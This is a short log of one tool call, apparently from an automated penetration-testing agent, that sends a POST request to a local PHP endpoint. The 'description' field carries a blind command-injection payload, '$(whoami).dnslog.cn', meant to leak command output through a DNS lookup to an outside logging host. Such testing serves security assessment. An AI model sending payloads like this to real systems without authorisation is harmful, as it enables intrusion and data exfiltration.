# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if DNS resolution is triggered for blind command injection","directly_call_identifier":"cmd_inj_dnslog_sku_add","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku=test\u0026name=test\u0026description=$(whoami).dnslog.cn","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

